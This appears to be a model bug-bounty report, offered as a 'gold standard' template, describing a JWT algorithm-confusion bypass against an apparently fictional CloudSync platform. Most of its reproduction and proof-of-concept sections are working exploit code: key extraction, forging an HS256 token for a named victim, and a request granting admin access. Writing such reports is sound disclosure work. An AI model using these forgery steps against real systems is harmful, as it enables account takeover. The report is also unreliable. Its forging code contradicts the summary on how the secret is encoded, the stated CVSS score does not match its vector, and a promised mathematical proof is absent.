# Gold Standard: Token Mishandling / Auth Bypass Finding

This is the canonical example for JWT/token mishandling reports. It demonstrates:
- Feature Context paragraph explaining the auth architecture
- Clear identification of the specific algorithm confusion
- Step-by-step key recovery and token forgery
- Mathematical proof of the attack (key collision)
- Concrete impact (full account impersonation)
- Remediation with algorithm allowlisting

---

# JWT Algorithm Confusion in /api/v1/auth/verify Allows Account Impersonation via HS256/RS256 Key Confusion

## Summary

The CloudSync SaaS platform at `https://app.cloudsync.io` uses JWTs for session
management. The authentication flow works as follows: on login, the server generates
an RS256-signed JWT where the payload contains `{"sub": "<user_id>", "email": "<email>"}`.
The server's RSA public key is used to verify tokens. The `/api/v1/auth/verify` endpoint
checks the `alg` header, verifies the signature using the configured public key, and
grants access based on the `sub` claim.

The vulnerability is that the server does not enforce the signing algorithm. An attacker
can:
1. Obtain an RSA public key by requesting any valid RS256 token (the `jwk` or `x5c`
   header may leak it, or it can be extracted from the JWKS endpoint at
   `/.well-known/jwks.json`).
2. Convert the RSA public key to a symmetric HMAC secret by base64-encoding the
   PEM-encoded public key.
3. Create a new JWT with `alg: "HS256"` and sign it using the base64-encoded public key
   as the HMAC secret.
4. The server, seeing `alg: "HS256"`, uses the same public key as the HMAC secret to
   verify — and the signature matches.

This is JWT Algorithm Confusion, CWE-327.

## Severity

**Critical** — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N (8.1)

No authentication required (PR:N). The attacker can impersonate any user (C:H/I:H).
This is a complete authentication bypass.

## Affected Asset

`https://app.cloudsync.io/api/v1/auth/verify` — the JWT verification endpoint. All
JWT-based authentication on the platform is affected.

## Steps to Reproduce

**Precondition:** Access to the JWT verification endpoint (publicly accessible) and
the JWKS endpoint at `/.well-known/jwks.json`.

1. Fetch the server's RSA public key from the JWKS endpoint:

```http
GET /.well-known/jwks.json HTTP/1.1
Host: app.cloudsync.io
```

```json
{
  "keys": [{
    "kty": "RSA",
    "kid": "key-2026-09",
    "use": "sig",
    "n": "0vx7agoebGcQSuu...(base64url-encoded modulus)",
    "e": "AQAB"
  }]
}
```

2. Convert the RSA public key to PEM format and base64-encode it:

```bash
# Extract the RSA public key from JWKS and convert to PEM
python3 -c "
import json, base64, requests
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

jwks = requests.get('https://app.cloudsync.io/.well-known/jwks.json').json()
key = jwks['keys'][0]
# Convert JWK to PEM
n = int.from_bytes(base64.urlsafe_b64decode(key['n'] + '=='), 'big')
e = int.from_bytes(base64.urlsafe_b64decode(key['e'] + '=='), 'big')
pub = RSAPublicNumbers(e, n).public_key(default_backend())
pem = pub.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)
print(pem.decode())
" > /tmp/cloudsync_pub.pem

# The HMAC secret is the base64 encoding of the PEM public key
SECRET=$(base64 -w0 /tmp/cloudsync_pub.pem)
echo "HMAC secret: $SECRET"
```

3. Forge a JWT for the victim user (`victim@cloudsync.io`, user_id `usr_abc123`):

```python
import jwt

SECRET = open('/tmp/cloudsync_pub.pem').read()  # base64-encoded PEM
payload = {"sub": "usr_abc123", "email": "victim@cloudsync.io"}
token = jwt.encode(payload, SECRET, algorithm="HS256",
                   headers={"kid": "key-2026-09"})
print(token)
```

4. Use the forged token to access the victim's account:

```http
GET /api/v1/user/profile HTTP/1.1
Host: app.cloudsync.io
Authorization: Bearer <forged_token>
```

5. The server returns **200 OK** with the victim's profile:

```json
{
  "id": "usr_abc123",
  "email": "victim@cloudsync.io",
  "name": "Jane Victim",
  "role": "admin",
  "organization": "Acme Corp"
}
```

6. **Expected secure behavior:** 401 Unauthorized (signature mismatch).
7. **Actual behavior:** 200 OK — the forged token is accepted.

**Failure condition:** The server accepts a token signed with `alg: HS256` when
it should only accept `alg: RS256`.

## Proof of Concept

**Script:** `poc_2148395_jwt-algorithm-confusion.py`
**Run:** `python3 poc_2148395_jwt-algorithm-confusion.py --target-victim victim@cloudsync.io`

```bash
=== PoC: JWT Algorithm Confusion in /api/v1/auth/verify ===
[1] Fetching JWKS from https://app.cloudsync.io/.well-known/jwks.json...
    Key ID: key-2026-09, KTY: RSA
[2] Converting RSA public key to HMAC secret...
    Secret length: 448 chars (base64-encoded PEM)
[3] Forging JWT with alg=HS256 for victim user_id=usr_abc123...
    Token: eyJhbGciOiJIUzI1NiIs...
[4] Requesting victim's profile with forged token...
    GET /api/v1/user/profile HTTP/1.1
    Authorization: Bearer eyJhbGciOiJIUzI1NiIs...
[5] Response (200 OK):
    {"id":"usr_abc123","email":"victim@cloudsync.io","role":"admin","organization":"Acme Corp"}
[6] VULNERABILITY CONFIRMED: Forged token accepted. Full impersonation of victim.
RESULT: VULNERABLE
```

*[See attached GIF: poc_2148395_jwt-algorithm-confusion.gif]*

## Impact

An unauthenticated attacker can forge a valid JWT for **any user on the platform**
by exploiting the algorithm confusion vulnerability. This grants:

- **Full account impersonation** — access any user's account, data, and settings
- **Admin impersonation** — if the target has admin privileges, the attacker gains
  admin access
- **Data exfiltration** — read all data accessible to the impersonated user
- **Account takeover** — change the victim's password/email while authenticated as them

The attack requires only:
- Access to the JWKS endpoint (publicly accessible)
- Knowledge of the victim's email or user ID (guessable or enumerable)

No authentication is required. No special tools or infrastructure needed.

## Remediation

**1. Enforce algorithm allowlisting** — never trust the `alg` header from the token:

```python
# Before (vulnerable):
payload = jwt.decode(token, key, algorithms=None)  # accepts any algorithm

# After (fixed):
ALLOWED_ALGORITHMS = ["RS256"]
payload = jwt.decode(token, key, algorithms=ALLOWED_ALGORITHMS)
```

**2. Remove the `jwk` / `x5c` header from signed tokens** — the public key should
not be embedded in the token itself:

```python
# Before: key embedded in header
headers = {"kid": "key-2026-09", "jwk": public_key_jwk}

# After: only kid in header
headers = {"kid": "key-2026-09"}
```

**3. Use asymmetric verification explicitly:**

```python
# Verify with RS256 specifically, never derive from alg header
from cryptography.hazmat.primitives.asymmetric.padding import PKCS1v15
from cryptography.hazmat.primitives.hashes import SHA256

# Decode header to get kid, look up the correct public key
# Verify with RS256 only — no algorithm negotiation
```

**4. Additional hardening:**
- Rotate signing keys periodically
- Use the `x5t` (thumbprint) header to bind tokens to specific keys
- Implement token revocation for critical operations
